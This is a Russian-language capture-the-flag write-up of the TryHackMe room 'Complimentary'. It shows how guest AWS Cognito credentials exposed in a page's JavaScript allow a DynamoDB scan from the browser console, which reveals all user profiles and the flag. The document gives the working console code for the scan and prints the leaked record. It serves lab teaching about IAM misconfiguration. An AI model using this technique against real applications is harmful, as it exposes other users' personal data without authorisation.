# 💻 Complimentary - TryHackMe Writeup
## 📋 Информация о машине
- **Название:** Complimentary
- **Сложность:** easy
- **Платформа:** AWS
- **Дата прохождения:** 23 декабря 2026

---

## 🔍 Разведка (Reconnaissance)

### 1. Первичный анализ веб-приложения

При посещении веб-приложения Byte Lotus Wellness отображается страница с сообщением об отсутствии данных wellness. На странице нет экрана входа — каждый посетитель автоматически получает гостевые учетные данные AWS из Cognito Identity Pool для сохранения предпочтений без регистрации.

В исходном коде страницы видны следующие константы:
```
const IDENTITY_POOL_ID = "us-east-1:836c0949-292d-4856-b532-52d5ca7bb688";
const AWS_REGION = "us-east-1";
const TABLE_NAME = "complimentary-GuestWellnessProfiles";
```
![Nmap Scan](img/1.png)

![Nmap Scan](img/2.png)
Приложение использует localStorage для генерации временного guest ID при первом визите и сохраняет его как `byteLotusGuestId`.
## 🔎 Перечисление (Enumeration)

### 2. Анализ конфигурации AWS в браузере

Открыв DevTools Console в браузере, можно увидеть, что приложение конфигурирует AWS SDK с Cognito Identity Credentials и создает экземпляр DynamoDB:
```
AWS.config.region = AWS_REGION;
AWS.config.credentials = new AWS.CognitoIdentityCredentials({
    IdentityPoolId: IDENTITY_POOL_ID
});
```

Ключевой момент: гостевые credentials позволяют обращаться к DynamoDB таблице `complimentary-GuestWellnessProfiles`. Приложение вызывает `getItem` только для своего guest ID, но это не означает, что другие записи недоступны.
## 🚪 Эксплуатация / Поиск флага

### 3. Создание экземпляра DynamoDB в консоли

В консоли браузера создаем новый экземпляр DynamoDB:
```
const dynamodb = new AWS.DynamoDB({ region: AWS_REGION });
```

![Nmap Scan](img/4.png)
### 4. Чтение всех профилей из таблицы

Вместо использования `getItem` с конкретным guest ID, выполняем `scan` для получения всех записей из таблицы:
```
dynamodb.scan({

    TableName: "complimentary-GuestWellnessProfiles"

}, function(err, data) {

    if (err) {

        console.error("Ошибка:", err);

    } else {

        console.log("Успех! Данные:", JSON.stringify(data, null, 2));

    }

});
```

![Nmap Scan](img/5.png)

### 5. Анализ полученных данных

В ответе видим несколько профилей гостей. Один из них принадлежит пользователю "Lambo (@0xMia)" с guest ID `guest-lambo`:
```
{

    "guest id": {"S": "guest-lambo"},

    "email": {"S": "lambo@hackerholidays.thm"},

    "name": {"S": "Lambo (@0xMia)"},

    "password": {"S": "escalation only"},

    "location": {"S": "25.2048,55.2708"},

    "notes": {"S": "If you're reading this, the wellness app's guest role can read every profile, not just its own. THM{fr33_app_fr33_d4t4!]"}

}
```

![Nmap Scan](img/6.png)

В поле **notes** найден флаг:
```
THM{fr33_app_fr33_d4t4!}
```
## 🏁 Заключение

Машина Complimentary демонстрирует классическую ошибку конфигурации AWS IAM — чрезмерные разрешения для гостевых пользователей Cognito Identity Pool.

Цепочка атаки:

1. Обнаружение публичных AWS credentials в клиентском JavaScript коде
2. Использование Cognito Identity Pool для получения гостевых учетных данных
3. Прямое обращение к DynamoDB через консоль браузера
4. Выполнение `scan` вместо `getItem` для чтения всех записей таблицы

Ключевая уязвимость: IAM политика гостевой роли Cognito позволяет выполнять операцию `dynamodb:Scan` на таблице, хотя приложение использует только `getItem`. Это приводит к утечке данных всех пользователей через публичный интерфейс.

### 📚 Ключевые навыки:

- **AWS Reconnaissance**: Анализ клиентского JavaScript для обнаружения AWS credentials
- **Cognito Identity Pool**: Понимание механизма гостевой аутентификации AWS
- **DynamoDB Exploitation**: Разница между getItem и scan, использование scan для массового чтения данных
- **IAM Misconfiguration**: Эксплуатация чрезмерных разрешений гостевой роли
